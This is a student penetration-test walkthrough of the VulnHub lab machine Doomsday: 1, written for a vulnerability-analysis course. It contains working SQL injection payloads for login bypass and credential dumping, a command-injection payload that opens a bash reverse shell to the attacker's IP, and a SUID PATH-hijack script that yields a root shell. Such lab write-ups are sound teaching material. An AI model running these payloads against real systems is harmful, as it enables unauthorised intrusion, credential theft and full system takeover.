# Doomsday: 1 — Penetration Test Walkthrough

**Course:** IKB21403 / IKB21303 — Vulnerability Analysis
**Target Machine:** Doomsday: 1 (author: c0rruptedb1t) — VulnHub
**Difficulty:** Hard

---

## Lab Information

| Item | Value |
|------|-------|
| Attacker (Kali) | `192.168.56.101` |
| Target 1 — Control Server (stheno) | `192.168.56.105` |
| Target 2 — Device Server | `192.168.56.107` |
| Network | Host-Only Adapter (VirtualBox) |

Both virtual machines must be powered on at the same time. The Device Server (`.107`) is not directly reachable from the attacker; it can only be accessed through the Control Server.

---

## Objective

Stheno Corporation is developing a concealed "doomsday device". The objective of this assessment is to compromise the Control Server, escalate privileges to `root`, and analyse how the two servers communicate in order to understand how the device could be disabled.

This report documents the full exploitation chain from initial reconnaissance to root access on the Control Server, together with the vulnerabilities identified at each stage.

---

## Tools Used

`nmap`, `gobuster`, `netcat`, `sqlmap` with manual `curl`, John the Ripper, 7-Zip / `zip2john`, `radare2`, and `objdump` / `strings` / `file`.

---

## Methodology Overview

```
Reconnaissance -> Web Enumeration -> SQL Injection -> Password Cracking ->
POP3 Enumeration -> Development Package (AES ZIP) -> Binary Analysis & Patching ->
Foothold (Dev Shell -> Reverse Shell) -> Privilege Escalation (SUID PATH Hijack) ->
Root Access -> Doomsday Device Analysis
```

---

## 1. Reconnaissance

An initial connectivity check was performed against the Device Server. It did not respond to any ICMP requests, confirming that it is isolated behind the Control Server.

```bash
ping -c 4 192.168.56.107
```

![Ping to the Device Server](screenshots/fig01_ping_device_server.jpg)

**Figure 1.** The Device Server (`.107`) drops all packets (100% loss).

A full TCP port scan was then conducted against the Control Server.

```bash
sudo nmap -Pn -n -p- 192.168.56.105
```

![Nmap scan of the Control Server](screenshots/fig02_nmap_control_server.jpg)

**Figure 2.** Four open ports were identified: `22` (SSH), `80` (HTTP), `110` (POP3), and a custom service on `30109`.

---

## 2. Web Enumeration (Port 80)

The web application on port 80 displays a countdown page titled "TIME UNTIL DOOMSDAY DEVICE IS ACTIVATED — SYNCING WITH SERVER".

![Doomsday countdown page](screenshots/fig03_countdown_page.jpg)

**Figure 3.** The doomsday countdown landing page.

Directory enumeration revealed an open `/resources/` directory exposing the application's fonts, the `countdown.js` script, and image assets.

![Index of /resources](screenshots/fig04_resources_listing.jpg)

**Figure 4.** Directory listing of `/resources`.

The custom service on port 30109 was probed using Netcat. Regardless of the input supplied, it consistently responded with "Verison Out Of Date", indicating that it expects a specific client version.

```bash
printf 'VERSION\n' | nc -nv -w 5 192.168.56.105 30109
```

![Port 30109 banner](screenshots/fig05_port30109_banner.jpg)

**Figure 5.** The service on port 30109 returning "Verison Out Of Date".

---

## 3. SQL Injection (Login Portal)

The path `http://192.168.56.105/login/` presents the Stheno Corporation login portal.

![Stheno login portal](screenshots/fig06_login_portal.jpg)

**Figure 6.** The custom "Stheno Corporation" login portal.

An authentication bypass was achieved by submitting the following payload in the *Username* field:

```sql
admin' OR '1'='1'-- -
```

This granted access to an administrator page containing a *Query Email* function.

![SQL injection authentication bypass](screenshots/fig07_sqli_admin_bypass.jpg)

**Figure 7.** Authentication bypass successful, providing Administrator access.

The *Query Email* field was found to be a second injection point, vulnerable to UNION-based SQL injection (single column). The following payload was used to extract the entire users table.

```sql
' UNION SELECT group_concat(username,0x3a,password SEPARATOR 0x0a) FROM users-- -
```

![UNION-based credential extraction](screenshots/fig08_union_hash_dump.jpg)

**Figure 8.** UNION-based SQL injection disclosing eight username and MD5 hash pairs.

---

## 4. Password Cracking

The extracted hashes were saved to a file and cracked using John the Ripper. (Hashcat was attempted first but failed due to insufficient memory on the virtual machine.)

```bash
john --format=raw-md5 hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

![John the Ripper cracking the hash](screenshots/fig09_john_crack.jpg)

**Figure 9.** John the Ripper recovering the credentials `robert : dexter`.

---

## 5. POP3 Enumeration (Port 110)

Using the recovered credentials, the POP3 mail service was accessed and all messages were read. The mailbox contained several pieces of sensitive information.

```bash
nc -nv 192.168.56.105 110
```
```
USER robert
PASS dexter
LIST
RETR 1   (through RETR 8)
```

![POP3 login and mailbox listing](screenshots/fig10_pop3_mailbox.jpg)

**Figure 10.** Authenticating to the POP3 service and listing the mailbox.

![Emails disclosing sensitive information](screenshots/fig11_email_loot.jpg)

**Figure 11.** Emails disclosing the door code `7589`, a copy of the Main Controller, and the development software temporary password `E3!fBv$3`.

---

## 6. Downloading and Extracting the Development Package

The authenticated administrator page provided a "Download Stheno Development Package" link. The archive was retrieved using the authenticated session cookie and was found to be AES-encrypted. It was extracted using the recovered password.

```bash
7z x ~/doomsday/devpkg/SthenoDev.zip -o~/doomsday/devpkg/extracted -p'5Ve4QVgqrtmCbBfwWDh6QyTz3baLf6'
```

![Extraction of the AES-encrypted package](screenshots/fig12_zip_extraction.jpg)

**Figure 12.** Successful extraction of the development package: `Project Atlas.pdf`, `STHENODEV.mp4`, and the `SthenoDevTool` binary.

---

## 7. Binary Analysis and Patching

`SthenoDevTool` is the client application for the service on port 30109. When executed in client mode, it reported that the client had been "disabled until further notice", indicating a deliberate restriction.

![Development tool disabled](screenshots/fig13_devtool_disabled.jpg)

**Figure 13.** The client reports that it has been disabled.

The binary was reverse engineered in radare2 and three patches were applied to restore functionality:

1. The call to the "disabled" error routine was redirected to the genuine `ClientConnect()` function.
2. An artificial termination check (`exit()`) inside `ClientHandshake` was replaced with NOP instructions.
3. A deliberate `close()` call at the start of `RecieveThread` was replaced with NOP instructions to prevent the socket from being dropped.

![radare2 patching](screenshots/fig14_radare2_patch.jpg)

**Figure 14.** Neutralising the termination check with NOP instructions in radare2.

---

## 8. Gaining a Foothold

Newly created accounts in the development tool report that they require administrator approval. The approval logic is flawed: an account created with the format `username+1` (and authenticated using `pw+0`) is automatically approved.

![Account approval message](screenshots/fig15_account_approval.jpg)

**Figure 15.** Unapproved accounts are denied access; the naming flaw bypasses this control.

An approved account provided access to the internal development shell.

![Development shell access](screenshots/fig16_dev_shell.jpg)

**Figure 16.** Access to the internal development shell.

The development shell passes user input into `./bin/<input>` via `popen` and `system`, resulting in a command injection vulnerability. This was leveraged to obtain a reverse shell.

```bash
# Listener on the attacker machine
nc -lvnp 4444
```
```bash
# Payload submitted in the development shell
a;bash -c 'bash -i >& /dev/tcp/192.168.56.101/4444 0>&1'
```

![Reverse shell obtained](screenshots/fig17_reverse_shell.jpg)

**Figure 17.** Reverse shell obtained as `developer@stheno` and upgraded to an interactive TTY.

---

## 9. Privilege Escalation (SUID Binary)

A search for SUID binaries identified a custom executable owned by root.

```bash
find / -perm -4000 -type f 2>/dev/null
```

![SUID binary identified](screenshots/fig18_suid_codesigner.jpg)

**Figure 18.** The custom SUID binary `/home/developer/sandbox/bin/codesigner`.

The `codesigner` binary invokes `date` and `echo` using relative paths, making it vulnerable to a PATH hijacking attack.

```bash
cd /tmp
printf '#!/bin/bash\ncp /bin/bash /tmp/rootbash\nchmod +s /tmp/rootbash\n' > /tmp/date
chmod +x /tmp/date
export PATH=/tmp:$PATH
/home/developer/sandbox/bin/codesigner x
/tmp/rootbash -p
```

![PATH hijack resulting in root](screenshots/fig19_path_hijack_root.jpg)

**Figure 19.** The malicious `date` executes with root privileges, producing a SUID root shell (`euid=0`).

---

## 10. Post-Exploitation — Doomsday Device Analysis

With root access obtained, the flag was located. The public page `/var/www/html/flag.php` proxies the flag from the Device Server:

```php
$url='http://192.168.56.107/flag/flag.html';
```

![flag.php referencing the device server](screenshots/fig20_flagphp_device.jpg)

**Figure 20.** `flag.php` retrieves the flag from the Device Server (`.107`).

The flag is only served once the doomsday device on `.107` is disabled. The directory `/home/stheno/src/system/` contains the controller source code and the device control parameters.

![ICBM controller files](screenshots/fig21_icbm_controller.jpg)

**Figure 21.** The Main Controller source (`MC.cpp`, encrypted) and the `ICBM/` control parameters (`LAUNCHFLAG`, `FLIGHTPLAN`, `SEPERATE`, `THURST`, and others).

The Main Controller decrypts these parameters and issues commands to the Device Server. Fully disabling the device requires decrypting the controller and replaying a disable command, which represents the final stage of the assessment.

---

## Credentials and Loot Summary

| Item | Value |
|------|-------|
| Web credentials (cracked) | `robert : dexter` |
| Door code | `7589` |
| Development tool temporary password | `E3!fBv$3` |
| Development package AES ZIP password | `5Ve4QVgqrtmCbBfwWDh6QyTz3baLf6` |
| Development package path | `/login/A4YzJuxf6RxxNQF9/SthenoDev.zip` |
| Foothold account | `developer@stheno` |
| Final access level | `root` (euid=0) |

---

## Vulnerabilities Identified

| No. | Vulnerability | Impact |
|-----|---------------|--------|
| 1 | SQL Injection (authentication bypass and UNION-based) | Full database disclosure and administrator access |
| 2 | Weak password hashing (unsalted MD5) | Credentials recovered offline |
| 3 | Sensitive information disclosure via email (POP3) | Leakage of codes and passwords |
| 4 | Client-side kill switch in binary | Bypassed through patching |
| 5 | Broken account-approval logic | Unauthorised development shell access |
| 6 | Command injection in development shell | Remote code execution |
| 7 | SUID binary invoking relative paths | Privilege escalation to root |

---

## Conclusion

This machine required chaining a wide range of techniques rather than relying on a single exploit. The assessment progressed through SQL injection, offline password cracking, careful review of leaked email content, reverse engineering and patching of a deliberately disabled binary, abuse of a flawed approval mechanism combined with command injection to obtain a foothold, and finally a SUID PATH hijack to achieve root access.

The key takeaway is the importance of thorough and continuous enumeration. At each apparent dead end, the next piece of information was already present in material encountered earlier in the assessment, such as an email, a hidden path, or a disabled function.
